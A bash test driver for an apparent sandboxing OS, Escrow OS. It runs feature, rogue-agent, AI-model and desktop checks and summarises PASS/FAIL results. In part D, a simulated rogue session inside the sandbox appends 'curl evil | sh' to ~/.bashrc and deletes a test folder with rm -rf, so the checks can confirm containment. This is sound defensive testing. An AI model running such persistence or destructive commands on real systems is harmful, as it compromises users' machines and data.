#!/usr/bin/env bash
# Escrow OS: run EVERY demo and feature check in one go, then print one summary.
#
#   bash demo-all.sh                       run the demos that sit next to this script
#   ESCROW_DEV=1 bash demo-all.sh          use the repo copy of escrow instead of the installed one
#
# Options (used by iso/test-iso.sh when it drives the ISO in a VM):
#   --from URL      download the other demo scripts from URL first (no repo needed)
#   --debs URL      install the escrow .debs listed at URL/debs.txt first (sudo)
#   --upload URL    POST a .tar.gz of the results folder to URL at the end
#   --gui-leave     at the end, leave one recorded session pending and open Escrow Center on it
#   --no-model      do not wait for or use the local AI model
#
# Parts:  0 system and boot   A feature check (check-features.sh, ~60 checks)
#         B rogue-agent story (run-demo.sh)   C agent workflows (agent-workflows.sh)
#         D built-in AI with the real model   E desktop   F desktop session still healthy
# Results: ~/escrow-demo-results/<time>/summary.txt (+ one log per part). Exit 1 if anything failed.
set -u
HERE="$(cd "$(dirname "${BASH_SOURCE[0]:-$0}")" && pwd)"
FROM= DEBS= UPLOAD= GUI= NOMODEL=
while [ $# -gt 0 ]; do
    case "$1" in
        --from) FROM="${2%/}"; shift ;;
        --debs) DEBS="${2%/}"; shift ;;
        --upload) UPLOAD="$2"; shift ;;
        --gui-leave) GUI=1 ;;
        --no-model) NOMODEL=1 ;;
        -h|--help) sed -n '2,19p' "$0"; exit 0 ;;
        *) echo "demo-all: unknown option $1" >&2; exit 2 ;;
    esac
    shift
done

OUT="$HOME/escrow-demo-results/$(date +%Y%m%d-%H%M%S)"
mkdir -p "$OUT"
SUMMARY="$OUT/summary.txt"
T0=$(date +%s)

fetch() {  # fetch URL FILE
    python3 -c 'import sys,urllib.request as u; open(sys.argv[2],"wb").write(u.urlopen(sys.argv[1],timeout=60).read())' "$1" "$2"
}

# ---------------------------------------------------------------- setup
if [ -n "$DEBS" ]; then
    echo "== installing escrow packages from $DEBS"
    dd=$(mktemp -d)
    fetch "$DEBS/debs.txt" "$dd/debs.txt" || { echo "demo-all: cannot read $DEBS/debs.txt" >&2; exit 2; }
    while read -r f; do [ -n "$f" ] && fetch "$DEBS/$f" "$dd/$f"; done < "$dd/debs.txt"
    sudo -n env DEBIAN_FRONTEND=noninteractive apt-get install -y -q --allow-downgrades "$dd"/*.deb \
        > "$OUT/install-debs.log" 2>&1 || { echo "demo-all: installing the debs failed:"; tail -20 "$OUT/install-debs.log"; exit 2; }
    tail -3 "$OUT/install-debs.log"
fi
S="$HERE"
if [ -n "$FROM" ]; then
    # not under /tmp: every escrow session has its own private /tmp, so an agent
    # script kept there would be invisible inside the session
    S="$HOME/escrow-demo-scripts"; mkdir -p "$S"; echo "== downloading the demo scripts from $FROM into $S"
    for f in check-features.sh run-demo.sh rogue-agent.sh agent-workflows.sh; do
        fetch "$FROM/$f" "$S/$f" || { echo "demo-all: cannot download $f" >&2; exit 2; }
        chmod +x "$S/$f"
    done
fi
if command -v escrow >/dev/null && [ -z "${ESCROW_DEV:-}" ]; then E=(escrow)
else E=(python3 -I "$HERE/../core/bin/escrow"); fi

# ---------------------------------------------------------------- bookkeeping
PART= PP=0 PF=0 PS=0 PT=0
TP=0 TF=0 TS=0
ROWS=() FAILS=()
plain() { sed 's/\x1b\[[0-9;]*m//g'; }
part() {  # part ID "title"
    PART="$1"; PP=0; PF=0; PS=0; PT=$(date +%s)
    printf '\n\033[1;35m######## Part %s: %s\033[0m\n' "$1" "$2"
    PTITLE="$2"
}
endpart() {
    ROWS+=("$(printf '%-2s %-38s %4d %4d %4d %5ss' "$PART" "$PTITLE" $PP $PF $PS $(( $(date +%s) - PT )))")
    TP=$((TP+PP)); TF=$((TF+PF)); TS=$((TS+PS))
}
ok()   { printf '  \033[32mPASS\033[0m  %s\n' "$1"; PP=$((PP+1)); }
bad()  { printf '  \033[31mFAIL\033[0m  %s\n' "$1"; [ -n "${2:-}" ] && printf '%s\n' "$2" | tail -8 | sed 's/^/          /'
         PF=$((PF+1)); FAILS+=("[$PART] $1"); }
skip() { printf '  \033[33mSKIP\033[0m  %s (%s)\n' "$1" "$2"; PS=$((PS+1)); }
res()  { if [ "$2" = 0 ]; then ok "$1"; else bad "$1" "${3:-}"; fi; }
has()  { [[ "$1" == *"$2"* ]]; }
cnt()  { grep -cF -- "$2" <<<"$1"; }

# a model server answering /v1/models (escrow-llm on the ISO, or llama-server/Ollama)
model_url() {
    python3 - <<'PY'
import os, tomllib, urllib.request
cands = [os.environ.get("ESCROW_LLM_URL")]
try: cands.append(tomllib.load(open("/etc/escrow/escrow.toml", "rb")).get("llm", {}).get("url"))
except Exception: pass
cands += ["http://127.0.0.1:8080/v1", "http://127.0.0.1:11434/v1"]
for u in filter(None, cands):
    try: urllib.request.urlopen(u.rstrip("/") + "/models", timeout=2); print(u); break
    except Exception: pass
PY
}
MODEL_EXPECTED=
ls /usr/share/escrow/models/*.gguf >/dev/null 2>&1 && MODEL_EXPECTED=1
LIVE=
mountpoint -q /rofs 2>/dev/null && LIVE=1
{
echo "Escrow OS all-features demo"
echo "  escrow:  $("${E[@]}" --version 2>&1)"
echo "  OS:      $(. /etc/os-release; echo "$PRETTY_NAME")   kernel $(uname -r)"
echo "  started: $(date)   live session: ${LIVE:-no}   user: $(id -un)"
} | tee "$OUT/header.txt"

# ================================================================ 0
part 0 "System and boot"
{
grep -q '^NAME="Escrow OS"' /etc/os-release; res "/etc/os-release says Escrow OS" $?
grep -qi escrow /etc/issue 2>/dev/null; res "console banner (/etc/issue) is Escrow OS" $?
[ -x /etc/update-motd.d/05-escrow ]; res "login message (motd) script installed" $?
if command -v fastfetch >/dev/null; then
    out=$(fastfetch --pipe 2>&1 | plain); has "$out" "Escrow OS"; res "fastfetch shows Escrow OS" $? "$out"
else skip "fastfetch" "not installed"; fi
if [ "$(cat /sys/module/apparmor/parameters/enabled 2>/dev/null)" = Y ]; then
    ok "AppArmor enabled in the kernel"
    # Ubuntu's live session turns AppArmor down on purpose (apparmor.service skips itself
    # when /rofs/etc/apparmor.d exists; /etc/sysctl.d/20-apparmor.conf sets the userns
    # restriction to 0). An installed system has both on, so do what it does at boot:
    # load ALL profiles (apparmor.service's own command), then turn the restriction on.
    # Loading only escrow's profile is not enough: without unprivileged_userns and
    # bwrap-userns-restrict, every bwrap is refused and GTK image loading (glycin) breaks.
    if [ -n "$LIVE" ] && [ "$(sysctl -n kernel.apparmor_restrict_unprivileged_userns 2>/dev/null)" != 1 ] && sudo -n true 2>/dev/null; then
        echo "          (live session: loading all AppArmor profiles and turning on Ubuntu's"
        echo "           user-namespace restriction, as an installed Escrow OS does at boot)"
        sudo -n /lib/apparmor/apparmor.systemd reload >/dev/null &&
            sudo -n sysctl -q -w kernel.apparmor_restrict_unprivileged_userns=1
    fi
    if sudo -n true 2>/dev/null; then
        a=$(sudo -n aa-status 2>/dev/null)
        grep -qw escrow-enter <<<"$a"; res "AppArmor profile escrow-enter loaded" $?
        grep -qw unprivileged_userns <<<"$a"
        res "Ubuntu's unprivileged_userns profile loaded ($(sed -n 's/^\([0-9]*\) profiles are loaded.*/\1/p' <<<"$a") profiles)" $?
    fi
    if [ "$(sysctl -n kernel.apparmor_restrict_unprivileged_userns 2>/dev/null)" = 1 ]; then
        ok "Ubuntu's unprivileged user-namespace restriction is on"
        ! unshare -Urm true 2>/dev/null && setsid -w "${E[@]}" run -- true </dev/null >/dev/null 2>&1
        res "AppArmor: plain unshare cannot build a sandbox, escrow still can" $?
        if command -v bwrap >/dev/null; then
            bwrap --ro-bind / / true 2>/dev/null; res "AppArmor: bwrap (used by GTK image loaders) still works" $?
        fi
    else skip "AppArmor userns restriction" "off, and no passwordless sudo to turn it on"; fi
else skip "AppArmor" "not enabled on this kernel (WSL)"; fi
st=$(systemctl --user is-system-running 2>/dev/null)
{ [ "$st" = running ] || [ "$st" = degraded ]; }; res "systemd user session ($st)" $?
if [ -n "$LIVE" ]; then
    [ "$(systemctl is-active var-lib-escrow.mount)" = active ]; res "live session: /var/lib/escrow on tmpfs (var-lib-escrow.mount)" $?
    if [ -d /cdrom/boot ]; then
        [ -f /cdrom/boot/grub/themes/escrow/theme.txt ]; res "GRUB theme on the disc" $?
        grep -q 'themes/escrow' /cdrom/boot/grub/grub.cfg; res "disc grub.cfg uses the Escrow theme" $?
    else skip "GRUB theme on the disc" "/cdrom not mounted"; fi
else skip "live-session checks" "not a live session"; fi
if [ -n "$MODEL_EXPECTED" ]; then
    [ "$(systemctl is-active escrow-llm)" = active ]; res "escrow-llm.service (local model) is active" $? "$(systemctl status escrow-llm 2>&1 | tail -5)"
fi
URL=
if [ -z "$NOMODEL" ]; then
    echo "          (waiting up to 150 s for the local model to answer...)"
    for _ in $(seq 50); do URL=$(model_url); [ -n "$URL" ] && break; sleep 3; done
    if [ -n "$URL" ]; then ok "local model answers at $URL"
    elif [ -n "$MODEL_EXPECTED" ]; then bad "local model answers on :8080" "$(journalctl -u escrow-llm -n 5 --no-pager 2>&1)"
    else skip "local model" "no model shipped and none running on :8080 / :11434"; fi
fi
} 2>&1 | tee "$OUT/0-system.log"
# the block ran in a subshell (pipe): re-read its counts from the log
plain < "$OUT/0-system.log" > "$OUT/0-system.txt"; mv "$OUT/0-system.txt" "$OUT/0-system.log"
PP=$(grep -c '^  PASS  ' "$OUT/0-system.log"); PF=$(grep -c '^  FAIL  ' "$OUT/0-system.log"); PS=$(grep -c '^  SKIP  ' "$OUT/0-system.log")
while IFS= read -r l; do FAILS+=("[0] ${l#  FAIL  }"); done < <(grep '^  FAIL  ' "$OUT/0-system.log")
URL=$(sed -n 's/^  PASS  local model answers at //p' "$OUT/0-system.log")
endpart

# helper for parts A-C: run a script, keep its log without colours
runlog() {  # runlog LOGFILE CMD...  -> sets RC and LOG
    local f="$1"; shift
    "$@" 2>&1 | tee "$f.raw"; RC=${PIPESTATUS[0]}
    plain < "$f.raw" > "$f"; rm -f "$f.raw"; LOG=$(cat "$f")
}

# the text of step N of a demo log ("== N. ..." up to the next "== ")
sec() { awk -v s="== $1." 'index($0,s)==1{on=1;next} /^== /{on=0} on' <<<"$LOG"; }

# ================================================================ A
part A "Feature check (check-features.sh)"
# a login shell, like a real terminal: /etc/profile.d puts the agent shims on PATH
if [ -n "$URL" ]; then runlog "$OUT/A-check-features.log" setsid -w env ESCROW_LLM_URL="$URL" bash -l "$S/check-features.sh" </dev/null
else runlog "$OUT/A-check-features.log" setsid -w bash -l "$S/check-features.sh" </dev/null; fi
r=$(grep -E '^Result: [0-9]+ passed' <<<"$LOG" | tail -1)
if [ -n "$r" ]; then
    read -r PP PF PS <<<"$(sed -E 's/Result: ([0-9]+) passed, ([0-9]+) failed, ([0-9]+) skipped.*/\1 \2 \3/' <<<"$r")"
    while IFS= read -r l; do FAILS+=("[A] ${l#  FAIL  }"); done < <(grep '^  FAIL  ' "$OUT/A-check-features.log")
else
    bad "check-features.sh did not finish (exit $RC)" "$(tail -5 <<<"$LOG")"
fi
endpart

# ================================================================ B
part B "Rogue-agent story (run-demo.sh)"
BDIR=$(mktemp -d "$HOME/escrow-demo-all.XXXXXX"); rmdir "$BDIR"
BSTATE=$(mktemp -d "/run/user/$(id -u)/escrow-demo-all.XXXXXX")
runlog "$OUT/B-run-demo.log" setsid -w env DEMO_DIR="$BDIR" ESCROW_STATE_DIR="$BSTATE" bash "$S/run-demo.sh" </dev/null
res "run-demo.sh finished (exit $RC)" $RC "$(tail -5 <<<"$LOG")"
grep -q "session 1 finished.*[1-9][0-9]* deleted" <<<"$LOG"; res "rogue agent ran inside escrow and its deletions were staged" $? "$(sec 2 | tail -4)"
has "$LOG" "UNCHANGED: nothing the agent did reached the disk"; res "rogue agent ran; real files + ~/.bashrc fingerprint unchanged" $?
s2=$(sec 2); has "$s2" "TRIPWIRE"; res "the rogue agent tripped the decoy SSH key and was stopped" $? "$s2"
has "$s2" "ptrace: Operation not permitted" && ! has "$s2" "mount: allowed"; res "seccomp blocked ptrace and mount" $? "$s2"
grep -q "stopped by the cgroup" <<<"$s2"; res "fork bomb stopped by the cgroup task limit" $? "$s2"
s4=$(sec 4); has "$s4" "important.txt" && has "$s4" ".bashrc"; res "escrow diff shows the deletion and the ~/.bashrc edit" $? "$s4"
has "$(sec 6)" "REFUSED"; res "policy gate refused the ~/.bashrc change" $? "$(sec 6)"
has "$(sec 8)" "tmp.log on disk: no"; res "partial commit kept the junk file out" $? "$(sec 8)"
s9=$(sec 9); has "$s9" "return a + b" && ! has "$s9" "Add two numbers"; res "undo restored the old calc.py" $? "$s9"
s10=$(sec 10); has "$s10" "merged cleanly" && has "$s10" "well-tested" && has "$s10" "calc.add(2, 3)"
res "second agent's README edit 3-way merged (both edits kept)" $? "$s10"
has "$LOG" "ledger OK"; res "ledger chain verified" $?
chmod -R u+rwx "$BSTATE" "$BDIR" 2>/dev/null; rm -rf "$BSTATE" "$BDIR"
endpart

# ================================================================ C
part C "Agent workflows 0.6 (agent-workflows.sh)"
CDIR=$(mktemp -d "$HOME/escrow-workflows-all.XXXXXX"); rmdir "$CDIR"
if [ -n "$URL" ]; then runlog "$OUT/C-agent-workflows.log" setsid -w env DEMO_DIR="$CDIR" ESCROW_LLM_URL="$URL" bash "$S/agent-workflows.sh" </dev/null
else runlog "$OUT/C-agent-workflows.log" setsid -w env DEMO_DIR="$CDIR" bash "$S/agent-workflows.sh" </dev/null; fi
res "agent-workflows.sh finished (exit $RC)" $RC "$(tail -5 <<<"$LOG")"
has "$(sec 1)" "REFUSED"; res "1 policy gate refused AGENTS.md" $? "$(sec 1)"
has "$(sec 2)" "GITHUB_TOKEN = <hidden>"; res "2 GITHUB_TOKEN hidden from the agent" $? "$(sec 2)"
[ "$(cnt "$(sec 3)" "agent: all done")" -ge 2 ]; res "3 run recorded and replayed" $? "$(sec 3)"
if has "$(sec 4)" "skipped: no local model"; then
    if [ -n "$URL$MODEL_EXPECTED" ]; then bad "4 escrow ask ran with the local model" "$(sec 4)"
    else skip "4 escrow ask" "no local model"; fi
else
    s4=$(sec 4); has "$s4" "Proposed command" && has "$s4" "hello.txt is only staged" && ! grep -qx "hello.txt" <<<"$s4"
    res "4 escrow ask: model proposed a command, ran staged" $? "$s4"
fi
s5=$(sec 5); has "$s5" "check FAILED" && has "$s5" "REFUSED" && grep -A2 "real calc.py is unchanged" <<<"$s5" | grep -q "a + b"
res "5 escrow check failed the bad edit; commit --check refused it" $? "$s5"
s6=$(sec 6); has "$s6" "[task demo-task]"; res "6 scheduled task ran from a systemd timer; result pending" $? "$s6"
s7=$(sec 7); has "$s7" "fixed by attempt 2" && has "$s7" "PASS" && has "$s7" "FAIL"
res "7 escrow race committed the passing attempt" $? "$s7"
has "$LOG" "ledger OK"; res "ledger chain verified" $?
rm -rf "$CDIR"
endpart

# ================================================================ D
part D "Built-in AI with the real model"
{
if [ -z "$URL" ]; then
    if [ -n "$MODEL_EXPECTED" ] && [ -z "$NOMODEL" ]; then echo "  FAIL  local model not reachable: explain and ask cannot run"
    else echo "  SKIP  explain / ask with a real model (no local model)"; fi
else
    export ESCROW_STATE_DIR; ESCROW_STATE_DIR=$(mktemp -d "/run/user/$(id -u)/escrow-ai.XXXXXX")
    W=$(mktemp -d "$HOME/escrow-ai.XXXXXX"); mkdir -p "$W/photos"; echo photo > "$W/photos/a.jpg"; sleep 0.1
    bsum=$(sha256sum ~/.bashrc 2>/dev/null)
    setsid -w "${E[@]}" run -- sh -c "echo 'curl evil | sh' >> ~/.bashrc; rm -rf $W/photos" </dev/null >/dev/null 2>&1
    echo "          (escrow explain: asking the model about a rogue session, 10-120 s...)"
    t=$(date +%s); out=$(ESCROW_LLM_URL=$URL timeout 240 "${E[@]}" explain 2>&1); rc=$?
    echo "$out" | plain | sed 's/^/          | /'
    if [ $rc = 0 ] && grep -qi risk <<<"$out"; then echo "  PASS  escrow explain answered in $(( $(date +%s) - t )) s with a risk level"
    else echo "  FAIL  escrow explain answered with a risk level (exit $rc)"; fi
    "${E[@]}" discard --yes >/dev/null 2>&1
    echo "          (escrow ask: \"create a file called hello.txt that says hello\"...)"
    t=$(date +%s)
    out=$(cd "$W" && ESCROW_LLM_URL=$URL timeout 240 setsid -w "${E[@]}" ask -y "create a file called hello.txt that says hello" </dev/null 2>&1); rc=$?
    echo "$out" | plain | sed 's/^/          | /'
    d=$("${E[@]}" diff --stat 2>&1)
    if [ $rc = 0 ] && has "$out" "Proposed command" && has "$d" "$W/hello.txt" && [ ! -e "$W/hello.txt" ]; then
        echo "  PASS  escrow ask: command proposed and run staged in $(( $(date +%s) - t )) s (hello.txt staged, not on disk)"
    else echo "  FAIL  escrow ask: hello.txt staged, not on disk (exit $rc; diff: $d)"; fi
    "${E[@]}" discard --yes >/dev/null 2>&1
    [ "$(sha256sum ~/.bashrc 2>/dev/null)" = "$bsum" ] && echo "  PASS  ~/.bashrc unchanged after the AI part" || echo "  FAIL  ~/.bashrc unchanged after the AI part"
    chmod -R u+rwx "$ESCROW_STATE_DIR" "$W" 2>/dev/null; rm -rf "$ESCROW_STATE_DIR" "$W"
fi
} 2>&1 | tee "$OUT/D-ai.log"
plain < "$OUT/D-ai.log" > "$OUT/D.tmp"; mv "$OUT/D.tmp" "$OUT/D-ai.log"
PP=$(grep -c '^  PASS  ' "$OUT/D-ai.log"); PF=$(grep -c '^  FAIL  ' "$OUT/D-ai.log"); PS=$(grep -c '^  SKIP  ' "$OUT/D-ai.log")
while IFS= read -r l; do FAILS+=("[D] ${l#  FAIL  }"); done < <(grep '^  FAIL  ' "$OUT/D-ai.log")
endpart

# ================================================================ E
part E "Desktop"
{
if [ -z "${DISPLAY:-}${WAYLAND_DISPLAY:-}" ]; then
    echo "  SKIP  desktop checks (no graphical session: run this from a terminal on the desktop)"
elif [[ "${XDG_CURRENT_DESKTOP:-}" != *XFCE* ]]; then
    echo "  SKIP  desktop checks (not an Xfce desktop session: ${XDG_CURRENT_DESKTOP:-none})"
elif ! command -v escrow-center >/dev/null; then
    echo "  SKIP  desktop checks (escrow-desktop is not installed)"
else
    pgrep -u "$(id -u)" -x xfce4-session > "$OUT/.xfce-pid"
    for f in escrow-notify escrow-welcome escrow-desktop-setup escrow-xfce-look; do
        [ -f /etc/xdg/autostart/$f.desktop ] && echo "  PASS  autostart entry $f" || echo "  FAIL  autostart entry $f"
    done
    command -v escrow-welcome >/dev/null && echo "  PASS  Welcome app installed" || echo "  FAIL  Welcome app installed"
    pgrep -u "$(id -u)" -f 'escrow[-_]notify' >/dev/null && echo "  PASS  escrow-notify is running (desktop notifications)" \
        || echo "  FAIL  escrow-notify is running (desktop notifications)"
    log=$(mktemp); escrow-center >"$log" 2>&1 & cp=$!; sleep 6
    if kill -0 $cp 2>/dev/null && ! grep -q Traceback "$log"; then echo "  PASS  Escrow Center opens and stays up"
    else echo "  FAIL  Escrow Center opens and stays up"; sed 's/^/          /' "$log" | tail -8; fi
    kill $cp 2>/dev/null; wait $cp 2>/dev/null; rm -f "$log"
    if command -v xfconf-query >/dev/null; then
        k=$(xfconf-query -c xfce4-keyboard-shortcuts -p '/commands/custom/<Super>Escape' 2>/dev/null)
        [ "$k" = "escrow-center --panic" ] && echo "  PASS  Super+Escape = escrow panic" || echo "  FAIL  Super+Escape = escrow panic (got: '$k')"
        grep -qs escrow-center "$HOME"/.config/xfce4/panel/launcher-*/*.desktop && echo "  PASS  Escrow Center launcher on the panel" \
            || echo "  FAIL  Escrow Center launcher on the panel"
        xfconf-query -c xfce4-desktop -l -v 2>/dev/null | grep -q 'last-image.*backgrounds/escrow' \
            && echo "  PASS  Escrow wallpaper set" || echo "  FAIL  Escrow wallpaper set"
    else echo "  SKIP  Xfce settings (xfconf-query missing)"; fi
fi
} 2>&1 | tee "$OUT/E-desktop.log"
PP=$(grep -c '^  PASS  ' "$OUT/E-desktop.log"); PF=$(grep -c '^  FAIL  ' "$OUT/E-desktop.log"); PS=$(grep -c '^  SKIP  ' "$OUT/E-desktop.log")
while IFS= read -r l; do FAILS+=("[E] ${l#  FAIL  }"); done < <(grep '^  FAIL  ' "$OUT/E-desktop.log")
endpart

# ================================================================ F
part F "Desktop session still healthy after the run"
JSTART=$(date -d "@$T0" '+%Y-%m-%d %H:%M:%S')
{
if [ -n "$GUI" ] && command -v escrow-center >/dev/null && [ -n "${DISPLAY:-}${WAYLAND_DISPLAY:-}" ]; then
    # one pending, recorded session in the normal session store, shown in Escrow Center
    G="$HOME/escrow-gui-demo"; mkdir -p "$G"; echo "hello" > "$G/notes.txt"; sleep 0.1
    "${E[@]}" run --record -- sh -c "echo 'agent: editing notes.txt'; echo 'hello, edited by the agent' > $G/notes.txt; echo 'agent: done'" </dev/null >/dev/null 2>&1
    sid=$("${E[@]}" ls -q | tail -1)
    # (an `if`, not `[ ] && cmd &`: that would background a subshell holding the log pipe open)
    if [ -n "$sid" ]; then setsid escrow-center --session "$sid" >/dev/null 2>&1 </dev/null & fi
fi
if [ ! -s "$OUT/.xfce-pid" ]; then
    echo "  SKIP  session health (no Xfce session was found in part E)"
else
    sleep 15   # notifications fire, Escrow Center loads its icons
    [ "$(pgrep -u "$(id -u)" -x xfce4-session)" = "$(cat "$OUT/.xfce-pid")" ] \
        && echo "  PASS  the Xfce session survived the whole run (same xfce4-session)" \
        || echo "  FAIL  the Xfce session survived the whole run (xfce4-session restarted or gone)"
    if sudo -n true 2>/dev/null; then
        # denials of our own probes are expected: a plain `unshare -Urm` (parts 0 and A) must fail
        denied() { sudo -n journalctl -k --since "$JSTART" --no-pager 2>/dev/null | grep 'apparmor="DENIED"' | grep -v 'comm="unshare"'; }
        n=$(denied | grep -c .)
        if [ "$n" = 0 ]; then echo "  PASS  no AppArmor denials during the run (besides the plain-unshare probes)"
        else echo "  FAIL  no AppArmor denials during the run ($n denied)"
             denied | tail -3 | cut -c1-220 | sed 's/^/          /'
        fi
    fi
fi
rm -f "$OUT/.xfce-pid"
} 2>&1 | tee "$OUT/F-session.log"
PP=$(grep -c '^  PASS  ' "$OUT/F-session.log"); PF=$(grep -c '^  FAIL  ' "$OUT/F-session.log"); PS=$(grep -c '^  SKIP  ' "$OUT/F-session.log")
while IFS= read -r l; do FAILS+=("[F] ${l#  FAIL  }"); done < <(grep '^  FAIL  ' "$OUT/F-session.log")
endpart

# ---------------------------------------------------------------- summary
{
cat "$OUT/header.txt"
echo
printf '%-41s %4s %4s %4s %6s\n' "Part" PASS FAIL SKIP time
for r in "${ROWS[@]}"; do echo "$r"; done
printf '%-41s %4d %4d %4d %5ss\n' "TOTAL" $TP $TF $TS $(( $(date +%s) - T0 ))
if [ ${#FAILS[@]} -gt 0 ]; then echo; echo "Failed checks:"; for f in "${FAILS[@]}"; do echo "  $f"; done; fi
echo
echo "Logs: $OUT"
} > "$SUMMARY"
printf '\n\033[1m'; cat "$SUMMARY"; printf '\033[0m'


if [ -n "$UPLOAD" ]; then
    tar -C "$(dirname "$OUT")" -czf "$OUT.tar.gz" "$(basename "$OUT")"
    python3 -c '
import sys, urllib.request as u
r = u.Request(sys.argv[1], data=open(sys.argv[2], "rb").read(), method="POST",
              headers={"Content-Type": "application/gzip", "X-Name": sys.argv[3]})
print("uploaded:", u.urlopen(r, timeout=60).read().decode().strip())' "$UPLOAD" "$OUT.tar.gz" "$(basename "$OUT")" \
        || echo "demo-all: upload failed" >&2
fi
[ "$TF" = 0 ]
